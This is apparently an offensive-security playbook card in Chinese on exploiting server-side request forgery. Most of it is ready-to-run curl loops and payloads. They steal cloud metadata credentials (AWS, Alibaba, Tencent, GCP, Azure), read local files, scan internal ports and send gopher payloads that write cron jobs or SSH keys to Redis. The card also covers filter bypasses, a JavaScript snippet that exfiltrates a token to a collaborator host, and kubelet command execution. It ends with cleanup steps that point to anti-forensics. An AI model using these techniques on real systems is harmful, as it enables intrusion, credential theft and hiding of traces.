---
name: ssrf
aliases: ["url参数能读内网吗", "头像下载能不能打内网", "webhook能回连吗"]
description: >-
  服务端替我们发请求时用这张。触发：`url`/`image`/`webhook`/`import`/`preview`/`fetch`/`proxy`/`redirect`
  一类参数、PDF 生成（wkhtmltopdf / Chrome headless / puppeteer）、截图服务、远程头像与 RSS/CSV 导入、
  OAuth 元数据拉取、`X-Forwarded-Host` 回显；回显型 SSRF（响应体带内网 banner 或长度差）、盲 SSRF（只有 OOB 回调）。
  产出：一档判据（confirmed / blind / unverified / false-positive）+ 一条可复现原始请求 + 下一步交给谁。
group: inject
chain_stage: ④ 注入面·出网请求
absorbed:
  - offensive-ssrf（协议面矩阵、地址编码表、IMDSv2 两步法、无头浏览器/PDF 入口）
  - hunt-ssrf（OOB-Or-It-Didn't-Happen 闸门、单参数归因与负对照、base64/路径混淆绕过）
  - ssrf-server-side-request-forgery（验证家族表、协议路由表、Redis/Docker/ES 内网服务打点）
  - internal-ssrf-pivot（回显型 vs 转换型分级、错误签名端口指纹表、取数器行为坑、Nacos Derby）
  - ssrf-verification-and-escalation（三层证据：出网/回读/执行、存储型字段回读判据）
  - ssrf-testing（deny-list 必漏地址库、内网打点速查）
  - ssrf-methodology（库→协议支持表、PDF 注入点、与 XXE 的交集）
  - web-ssrf（Azure 168.63.129.16、64:ff9b::/96、IPv6-mapped 绕过）
  - php-ssrf-audit（源码 sink 清单、重定向后的二次校验）
  - cloud-metadata-harvesting（OpenStack/OVH 端点、K8s svc DNS 枚举、provider 指纹）
version: 1.0.0
---

# SSRF（服务端替我们发请求）

## 一、触发信号

- 参数名（先按这张表全站抓一遍）：`url` `uri` `path` `src` `dest` `redirect` `callback` `return` `next` `data` `reference` `site` `html` `imageUrl` `img_url` `media_url` `site_url` `feed` `target` `proxy` `link` `endpoint` `host` `port` `to` `out` `view` `dir` `origin` `source` `load` `fetch` `api` `base_url` `api_url` `rpc_url` `domain` `validate` `continue`。
- 端点名：`/api/*/preview` `fetch` `import` `webhook` `proxy` `render` `link` `screenshot` `export` `validate` `convertUrl2Pdf` `onlyofficeCallBackPreview`；后台「插件/集成/存储/迁移」配置里成对出现的 `detail` 读 + `paramsUpdate` 写 + `test`/`connect`/`detect` 触发。
- 回显特征（拿到就基本定案）：响应体出现 `SSH-2.0-`、`-ERR unknown command`、`redis_version:`、`220 `（FTP/SMTP banner）、`"cluster_name"`（ES）、`<title>Kibana`、`root:x:0:0`；或取数器把 libcurl 原文回给我们：`Connection refused` / `Empty reply from server` / `Could not resolve: gopher (Misformatted domain name)`。
- 盲打特征：外部 URL 与内网 URL 的**状态码/长度/耗时**三点不一致；参数值被服务端改写成 OSS/CDN/本地路径（说明拉了并**存了**，有回读通道）；保存 webhook/头像后**另一个接口**才触发。
- 环境侧：响应里有 `Via: 1.1 internal-proxy`、`X-Cache` 泄露内网主机名、`X-Forwarded-For` 原样回显；JS 包里 `axios.get(params.url)` / `requests.get(req.args["url"])` / `follow_redirects=true`。

## 二、判据（四档）

| 档 | 门槛 | 记什么 |
|---|---|---|
| `ssrf-confirmed` | ① 回显型：响应体出现内网服务的 banner，**或** 200 且 `size_download` 与基线差 >200 字节；② 换第二个内网目标（另一端口/另一台）复现同一差异，排除硬编码；③ `file://` 读到 `root:x:0:0` 或 `file:///etc/hostname` 内容 | 入口 + 抓到的 banner/文件片段 + 两条原始请求 |
| `ssrf-blind` | OOB 侧收到 HTTP 请求且源 IP 为云厂商段（或目标出口 IP）+ UA 固定；**并且**逐参数独立 payload 能把回调归因到唯一参数；负对照参数零回调 | 子域标签 → 参数 的对应表 + 回调原文 |
| `ssrf-unverified` | 只有报错里回显了我们给的 URL；只有状态码差异；只有时间差；OOB 只有 DNS 解析没有 HTTP 请求；`gopher://` 被 `Could not resolve` 挡回 | 记排除方向，不进报告 |
| `false-positive` | 回显的是我们提交的 URL 字符串本身（错误页格式化）；报错来自 URL 校验器（`invalid url` / `域名不合法`）；换一个无害 URL 得到同样的 500；内网 302 到登录页被当成功 | 记排除原因 |

硬门槛：`ssrf-blind` 不得写成「可读 metadata / 可拿临时凭据 / 可打内网」——**出网 ≠ 能读**，无回读通道时结论只到「仅出网探测」。

## 三、命令

### 3.1 先定原语档（回显型 / 盲型）

```bash
curl -s -m 15 -o /dev/null -w 'base %{http_code} %{size_download}\n' '<TARGET>/api/preview?url=https://example.com/'
curl -s -m 15 -o /dev/null -w 'test %{http_code} %{size_download}\n' '<TARGET>/api/preview?url=http://127.0.0.1:8080/?z='
# 判据：两条差 >200 字节 = 回显型，走 3.3/3.4；一样 = 按盲型走 3.6
```

取数器会往我们的 URL 后**拼固定路径/参数**，所以真实路径由 `?` 之前决定：写成 `?url=http://<内网>/<路径>?z=`，`?z=` 把拼接物吃进查询串。

### 3.2 协议面（http / https / gopher / dict / file / ldap）

```bash
for p in 'file:///etc/passwd' 'file:///proc/self/environ' 'file:///var/run/secrets/kubernetes.io/serviceaccount/token' \
         'dict://127.0.0.1:6379/info' 'gopher://127.0.0.1:6379/_%2A1%0D%0A%244%0D%0Aping%0D%0A' \
         'ldap://<COLLAB>:389/' 'https://127.0.0.1:8443/'; do
  printf '%-72s ' "$p"; curl -s -m 15 -G '<TARGET>/api/fetch' --data-urlencode "url=$p" -w ' %{http_code} %{size_download}\n'
done
```

| 库/运行时 | `file://` | `gopher://` | `dict://` | 判据 |
|---|---|---|---|---|
| PHP curl | ✅ | ✅ | ✅ | 全协议面，优先找 PHP 取数器 |
| Python requests | ❌ | ❌ | ❌ | 只认 http/https，`file://` 直接异常 |
| Python urllib / Java URLConnection | ✅ | ❌ | ❌ | 能读文件不能打 raw TCP |
| Node node-fetch / Go net/http | ❌ | ❌ | ❌ | 只剩 HTTP 面 |

非 http scheme 回 `Could not resolve: gopher (Misformatted domain name)` = 该入口只认 http/https，**gopher 打 Redis 这条链在此判死**（不是 WAF、不是 curl 限制）；先测协议支持再写 RESP payload。

### 3.3 云元数据四家（＋容器/OpenStack 兼容位）

```bash
# AWS IMDSv1：一条就出角色名，再取该角色凭据
curl -s -G '<TARGET>/api/fetch' --data-urlencode 'url=http://169.254.169.254/latest/meta-data/iam/security-credentials/'
curl -s -G '<TARGET>/api/fetch' --data-urlencode 'url=http://169.254.169.254/latest/meta-data/iam/security-credentials/<ROLE>'
# AWS IMDSv2：纯 GET 常 405；需要 SSRF 能发 PUT + 自定义头（webhook 类入口才有）
curl -s -X PUT 'http://169.254.169.254/latest/api/token' -H 'X-aws-ec2-metadata-token-ttl-seconds: 21600'
# 阿里云：先列角色，再取该角色临时凭据
curl -s -G '<TARGET>/api/fetch' --data-urlencode 'url=http://100.100.100.200/latest/meta-data/ram/security-credentials/'
# 腾讯云（CVM 走 IP，轻量/CVM 都认这个域名）
curl -s -G '<TARGET>/api/fetch' --data-urlencode 'url=http://metadata.tencentyun.com/latest/meta-data/cam/security-credentials/'
# GCP：缺 Metadata-Flavor 必 403（无头入口打不动，改打 EC2 兼容路径看是否 404）
curl -s -G '<TARGET>/api/fetch' --data-urlencode 'url=http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token' -H 'Metadata-Flavor: Google'
# Azure：缺 Metadata: true 必 400；168.63.129.16 是 WireServer 别名，deny-list 常漏
curl -s -G '<TARGET>/api/fetch' --data-urlencode 'url=http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/' -H 'Metadata: true'
# 其它兼容位
curl -s -G '<TARGET>/api/fetch' --data-urlencode 'url=http://169.254.170.2/v2/credentials/'
curl -s -G '<TARGET>/api/fetch' --data-urlencode 'url=http://169.254.169.254/openstack/latest/meta_data.json'
```

判据：返回含 `AccessKeyId`+`SecretAccessKey`+`SecurityToken`（AWS）、`"AccessKeyId":"STS.`（阿里）、`access_token`+`expires_in`（GCP）、`"access_token":"ey`（Azure）、`ovh-token`（OVH）= `ssrf-confirmed`；空体/403 先判断是不是缺头，不当作「没有 metadata」。provider 指纹：`availability-zone: nova` → OpenStack；`/latest/meta-data/` 200 而 `/computeMetadata/v1/` 404 → EC2 兼容端点（无需头）；同一 URL 多打几次会落到不同节点（LB），多读几份收多套 token。

### 3.4 内网探活与端口指纹（回显型当扫描器，不看超时看错误签名）

| 回显 | 含义 |
|---|---|
| `HTTP <code>`（401/403/302 都算） | 有 HTTP 服务：401=鉴权活着、403=白名单、302=跳转 |
| `Connection refused` | 端口闭 —— 据此确定开放集 |
| `Empty reply from server` | 连通但**不先说话的非 HTTP 服务**（Redis / Memcached） |
| `Received HTTP/0.9 when not allowed` | 二进制握手先到（MySQL 类） |
| `wrong version number` | 用 `https://` 打了明文端口 ⇒ 换 `http://` |
| `Connection reset by peer` | 端口活但服务主动断（强制 HTTPS 面板、只认特定 Host） |
| `Connection timed out` | 过滤 —— 不等于「存在但静默」 |

```bash
for p in 2375 2376 6379 9200 15672 6443 10250 2379 7001 8080 8848 10000; do
  printf '%5s ' $p; curl -s -m 8 -G '<TARGET>/api/fetch' --data-urlencode "url=http://127.0.0.1:$p/" -w ' %{http_code} %{size_download}\n'
done
# dict:// 做 banner 探测；redis 回 -ERR unknown command 'CLIENT' 即确认
curl -s -G '<TARGET>/api/fetch' --data-urlencode 'url=dict://127.0.0.1:6379/info'
# gopher 最小包：*1\r\n$4\r\nping\r\n ⇒ %2A1%0D%0A%244%0D%0Aping%0D%0A（CRLF 必须编码成 %0D%0A）
curl -s -G '<TARGET>/api/fetch' --data-urlencode 'url=gopher://127.0.0.1:6379/_%2A1%0D%0A%244%0D%0Aping%0D%0A'
# 手搓任意 RESP 包：先 hex 再逐字节 %XX（$N 是紧随其后的字节数，用错长度整包作废）
printf '*3\r\n$3\r\nset\r\n' | xxd -p | tr -d '\n' | sed 's/../%&/g'
gopherus --exploit redis   # 吐完整 gopher:// 串（写 crontab / authorized_keys）
gopherus --exploit mysql   # MySQL 是 server-first：必须先有完整 auth 包，用这个生成，别手算
```

首批高价值面：Docker `2375/2376` 未授权、`/actuator/{,env,heapdump,logfile}`、Webmin `10000`、RabbitMQ 管理台 `15672`、ES `9200/_cat/indices`、Nacos `8848`、WebLogic `7001`、`/druid/index.html`、`/v3/api-docs`。

### 3.5 绕过（地址编码 / 解析差异 / 跳转 / 编码层）

```bash
U=( 'http://127.0.0.1:8080/' 'http://127.1:8080/' 'http://2130706433:8080/' 'http://0x7f000001:8080/' \
    'http://0177.0.0.1:8080/' 'http://[::1]:8080/' 'http://[::ffff:127.0.0.1]:8080/' \
    'http://[64:ff9b::a9fe:a9fe]/latest/meta-data/' 'http://169.254.169.254.nip.io/latest/meta-data/' \
    'http://localtest.me:8080/' 'http://<ALLOWED_HOST>@127.0.0.1:8080/' 'http://127.0.0.1:8080#@<ALLOWED_HOST>/' )
for u in "${U[@]}"; do curl -s -m 12 -G '<TARGET>/api/fetch' --data-urlencode "url=$u" -o /dev/null -w "%{http_code} %{size_download}  $u\n"; done
```

- DNS rebinding（校验一次、取数再解析一次）：`http://make-<我方IP>-169.254.169.254-rbndr.us/latest/meta-data/`、`http://1u.ms/A-127.0.0.1:1-2`，0-TTL 轮换要 2–3 发才赢一次竞态。
- 跳转链（只校验首跳）：`python3 -c "from http.server import*;HTTPServer(('0.0.0.0',80),type('R',(BaseHTTPRequestHandler,),{'do_GET':lambda s:(s.send_response(302),s.send_header('Location','http://169.254.169.254/latest/meta-data/'),s.end_headers())})).serve_forever()"`；**307 保留方法**，能把只能 GET 的入口升级成对内网写接口的 POST。
- 编码层：`url=http%253A%252F%252F169.254.169.254%252F`（双编码）、`/proxy/aHR0cDovLzE2OS4yNTQuMTY5LjI1NC8=/x.js`（base64 进路径）、`/;/;/resource/md/get/url?url=...`（前端路径归一化差异）；先判它解码一遍还是两遍。
- 判据：改写后拿到与直连一致的回显（同 banner 同长度），而直连被 403/空体 = 绕过成立；改写后连外部 URL 都失败 = 整体被 WAF 拦，别继续试变体。

### 3.6 盲打 OOB（一站一 payload，带负对照）

```bash
interactsh-client -v -o oob.log                                  # 或 Burp Collaborator / webhook.site token
curl -s -G '<TARGET>/api/fetch' --data-urlencode 'url=http://a1.<COLLAB>/' -o /dev/null   # 只动 url，等 30–120s
curl -s -G '<TARGET>/api/fetch' --data-urlencode 'apiUrl=http://a2.<COLLAB>/' -o /dev/null
# 逐个参数、逐个新 payload、请求之间拉一次结果：a1 有回调 = url 是 sink，a2 无 = 负对照
```

自建监听器三条硬要求：只放 **80**（云安全组通常只开 80）；回包必须 `HTTP/1.0` + `Connection: close`（1.1 keep-alive 会吊住取数客户端 → 平台整体超时，看起来像「目标不通」）；过滤公网噪音，真实取数方是**内网出口 IP + 固定 UA**（实测 `Mozilla/5.0 (X11; Linux x86_64, rv:102.0)`、`Java/1.8.0_212`）。每轮扫描塞一条已知可用原语做基线，否则「0 命中」无法区分「没有 SSRF」和「监听器坏了」。

判据：`oob.log` 里该子域出现 A 查询或 HTTP 请求、`remote-address` 是云厂商段/目标出口 IP = `ssrf-blind`；只有 DNS 无 HTTP = 停在解析层，按 `ssrf-unverified`。

### 补充：hunt-ssrf 的可执行细节

**反例先记住（这类「看起来像 SSRF」的判定最贵）**：SharePoint `/_layouts/15/download.aspx?SourceUrl=` 回 500 且标题里带 `The Web application at <我的URL> could not be found`——看着像服务端处理了 URL，实测 **38 条带 Collaborator 标记的 payload、12+ 个吃 URL 的参数，零 DNS/HTTP 回调**。那句是错误字符串格式化（SP 内部 `SPFile/SPWebApplication` 解析器），不是取数器。结论：**没有任何回调就不写 SSRF**。

**先判「盲」还是「全回读」，一条请求定生死**：

```bash
curl -s -G '<TARGET>/api/fetch' --data-urlencode 'url=https://example.com/' -H 'Content-Type: application/json'
# 响应里出现 {"statusCode":200,"data":"<!doctype html>…<title>Example Domain</title>…"} ⇒ full-read
# 只有状态码/耗时差异 ⇒ blind，按本卡 §3.6 走 OOB，且不得升格成「可读 metadata」
```

**参数发现（人工列不全时用 ffuf 扫参数名）**

```bash
ffuf -w /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt \
  -u "https://<TARGET>/api/endpoint?FUZZ=https://<COLLAB>/" -fs 0 -mc all
```

**源码/白盒 sink 三连 grep**（有源码或 sourcemap 时最快的路径）

```bash
grep -rE "(fetch|curl|urllib|requests\.get|http\.get|axios\.get)\s*\(" --include="*.py" --include="*.js" --include="*.go"
grep -rE "(url|uri|endpoint|redirect|src|source)\s*=\s*req\.(query|body|params)" --include="*.js"
grep -rE "(follow_redirects|allow_redirects|followRedirects)\s*=\s*[Tt]rue"      # 只校验首跳的经典成因
```

**无头浏览器/渲染型入口（PDF、截图、预览）的外带**：响应体被吞时用子域编码把数据带出来——

```javascript
fetch('http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token',
      {headers:{'Metadata-Flavor':'Google'}}).then(r=>r.text())
  .then(d=>{ new Image().src='https://'+btoa(d).slice(0,50)+'.<COLLAB>/'; });
```

**K8s 聚合层的 302 链（把 SSRF 变成集群级读权限）**：能注册 API 扩展服务时返回 `302 Location: http://127.0.0.1:6443/api/v1/secrets`，聚合代理若自动跟随跳转又不重新校验目标，就会以**集群凭据**去取 secret 并把结果回给我们——低权限注册能力直接升到全集群读。

**Attribution 纪律**：每个候选参数用**全新子域**单独发一发、中间拉一次结果；四个字段一发批量打出去，回调到了也说不清是哪个 sink（必须重测）。每轮都塞一条已知可用原语做基线，否则「零命中」无法区分「没有 SSRF」与「监听器坏了」。

### 补充：offensive-ssrf 的可执行细节

**渲染型入口（PDF / 截图 / 图表）用 SVG 承载 iframe**——比直接给 URL 更容易绕过取数器的 scheme 校验：

```xml
<svg xmlns:xlink="http://www.w3.org/1999/xlink" width="800" height="500">
  <foreignObject width="800" height="500"><body xmlns="http://www.w3.org/1999/xhtml">
    <iframe src="http://169.254.169.254/latest/meta-data/" width="800" height="500"></iframe>
  </body></foreignObject>
</svg>
```

**IMDSv2 走 SSRF 的两种可行入口**（纯 GET 打不动，回 405）：① 入口本身支持 PUT（webhook、API 网关）；② body 里可控 `method`/`headers` 字段——`{"url":"http://169.254.169.254/latest/api/token","method":"PUT","headers":{"X-aws-ec2-metadata-token-ttl-seconds":"21600"}}`，拿到 token 再打 `iam/security-credentials/<ROLE>`。

**内网面清单（拿到回显型 SSRF 后按这张表铺）**

```bash
# K8s：kubelet 直接执行
curl 'http://127.0.0.1:10250/pods'; curl -X POST 'http://127.0.0.1:10250/run/<ns>/<pod>/<ctr>' -d 'cmd=id'
curl 'http://127.0.0.1:10255/pods'                    # legacy 只读端口，常还开着
# 服务网格控制面
curl 'http://127.0.0.1:15000/config_dump' '…:15000/clusters' '…:15000/certs'   # Envoy admin：全 mesh 配置与证书
curl 'http://127.0.0.1:8080/debug/endpointz'          # Pilot 服务发现
curl 'http://127.0.0.1:4191/metrics'                  # Linkerd：拓扑泄露
curl 'http://127.0.0.1:8500/v1/agent/self' '…/v1/catalog/services'            # Consul
# 集群内服务发现（DNS 名直接可达）
curl 'http://grafana.monitoring.svc.cluster.local:3000' 'http://prometheus.monitoring.svc.cluster.local:9090/api/v1/query?query=up'
curl 'http://argocd-server.argocd.svc.cluster.local' 'http://kubernetes-dashboard.kube-system.svc.cluster.local'
# 容器运行时 socket（入口支持 unix:// 时）
curl 'http://<TARGET>/?url=unix:///var/run/docker.sock:/v1.40/containers/json'
```

**解析器差异的少见变体（前面的编码表用完再上这些）**：`http://127.1.1.1:80\@127.2.2.2:80/`、`http://127.1.1.1:80:\@@127.2.2.2:80/`、`0://evil.com:80;http://google.com:80/`、Unicode 圈字 `http://ⓔⓧⓐⓜⓟⓛⓔ.ⓒⓞⓜ`、zone-scoped IPv6 `http://[fe80::1%25lo0]:80`、纯编码 `http://%32%31%36%2e%35%38%2e%32%31%34%2e%32%32%37`、`http://0xNaN.0xNa0x0NaN` 这类 NaN 变体（部分解析器会当 0.0.0.0）。

**HTTP/2 连接复用（coalescing）绕过 host 白名单**：同一证书 SAN 覆盖的两个域名会复用同一条 TLS 连接——白名单校验过的主机名与实际 `:authority` 不一致时，过滤器看到的和真正访问的可能不是同一台。防护侧要求 SNI 与 `Host` 每次一致，正是因为这个。

**时间型判定**：`http://slowwly.robertomurray.co.uk/delay/5000/url/http://www.google.com` 让入口明显变慢，用来确认「服务端真的在等这个 URL」。

## 四、升级路径

| 拿到什么 | 下一步 | 交给谁 |
|---|---|---|
| 云元数据凭据（AK/SK、STS、SA token、ovh-token） | 控制面枚举 → 提权 → 跨账号 AssumeRole | `nonweb/cloud-iam-privesc` |
| metadata 里的 STS + bucket/endpoint | 直读对象存储 | `file/object-storage-unauth` |
| 内网 HTTP 面（actuator/heapdump、ES `_cat`、Nacos、Druid、内网 API） | 铺面：存活 / 端口 / 指纹 / 接口 | `postexp/internal-pivot-scan` |
| redis / mysql / memcached 未授权 | 写 cron、写 key、UDF、读库 | `lpe/db-privesc` |
| K8s SA token / apiserver 可达 / kubelet 10250 | 集群内横向与逃逸 | `nonweb/k8s-container-escape` |
| `file://` 读到任意文件（env、私钥、配置） | 凭据提取与再登录 | `postexp/host-credential-harvest` |
| 只有 OOB 回调，没有回读 | 记 `candidate` 进台账，不进报告，回去打认证/授权面 | `route/evidence-gate` |
| 要长期稳定通道 | 落地进程 + socks5，别指望 SSRF 当隧道 | `postexp/tunnel-c2` |

## 五、常见假阴性（判成"没有 SSRF"最亏的几条）

1. **DNS 只解析不连接**：OOB 只有 A 查询、没有 HTTP 请求，就写「存在 SSRF」——那只能证明解析器读到了域名；把结论压回 `unverified`，别按盲打记账。
2. **白名单只看前缀**：`https://allowed.com.evil.net/`、`https://allowed.com@169.254.169.254/`、`https://allowed.com/redirect?url=` 全部过前缀校验；改写后必须重测同一内网目标，不要因为直连被拦就收工。
3. **出网被限时 OOB 收不到**：目标只放 SaaS 白名单（github/api.telegram/对象存储）时，自建 VPS 的 80 打不动；改把回调落到被放行的域名（Gist、对象存储、Telegram Bot）再判，别直接写「无 SSRF」。
4. **内网 302 到登录页被当成功**：`302` 只说明端口活着 + 有 HTTP 服务，取数器跟随后拿到的是一张登录页；看 `Location` 与 landing 页标题，别把「跳到 /login」写成「读到内网管理台」。
5. **gopher 需要 CRLF 编码**：`\r\n` 必须是 `%0D%0A`，`$N` 是紧随其后的**字节数**，长度错一位整包作废；很多「gopher 打不通」其实是编码错，不是被拦。先用 `*1\r\n$4\r\nping\r\n` 打出 `+PONG` 做基线。
6. **取数器拼接尾巴 / Java 取数器不转 userinfo 与自定义头**：URL 以裸 `?` 结尾会把拼接物拼坏；`http://u:p@host/` 对 Java 型取数器无效（Basic 认证型内网服务打不通），要判定就打自己的监听器看有没有收到 `Authorization` 头，一发定死。
7. **存储型字段只看提交响应**：接口回 `code:0` 但字段被服务端改写成了 OSS/CDN 地址 ⇒ 服务端拉了也存了；回读 `profile`/`detail`/`list` 拿到二次读通道，别把「只拉不存」和「拉了能回读」搞混。
8. **库不支持协议**：`gopher://`/`file://` 在 Python requests、Node fetch、Go net/http 上根本没有实现，回的是 `Misformatted domain name`；不是目标拦的。

## 六、清理与留痕

- 停监听器用 pidfile：`kill "$(cat oob.pid)"`；别 `pkill -f`（会匹配到自己命令行而自杀）。
- 关 302/307 跳板与临时 DNS 记录；自建 rebinding 域名撤掉 A 记录。
- 目标侧：把改过的 webhook / 头像 / 集成配置改回原值，删掉自己建的 `test`/`detect` 触发记录；`gopher` 写进去的 cron / key / webshell 按 `postexp/anti-forensics` 收口。
- 证据只留四样：入口原始请求（可直接粘 Burp/Yakit）、OOB 回调原文（含源 IP + UA + 时间）、基线对照两条、元数据/内网响应原样落盘 `runs/ssrf/<ts>-<目标>.txt`。
- 元数据响应里的 AK/SK、token 进凭据库明文保存取证文件，报告正文脱敏中段；`ovh-token`、`eyJ...` 这类不写进随访文档。
- 限速纪律：大规模内网扫会触发应用层全局限流（目标侧封 ~45 s 冷却、出口 IP 信誉受损），按 `--rate-limit 2` 起、断点续扫，别把 OOB 当无限弹药。

## 七、与相邻卡分工

- `inject/xxe`：XML 外部实体只是 SSRF 的**一个入口**；实体面、DTD、OOXML/SVG 解析归 XXE，本卡从它的 OOB 结论接手往元数据/内网继续打。不要把 SSRF 的地址绕过表搬进 XXE 卡。
- `file/object-storage-unauth`：元数据拿到 STS/AK **之后**的对象存储枚举与批量读取归它；本卡只负责把凭据取回来。
- `postexp/tunnel-c2`：本卡只到「服务端能替我们发请求」，没有落地进程、没有 socks5；要把内网变成可用通道必须另起进程，边界就在这条线上——SSRF 不当隧道用。
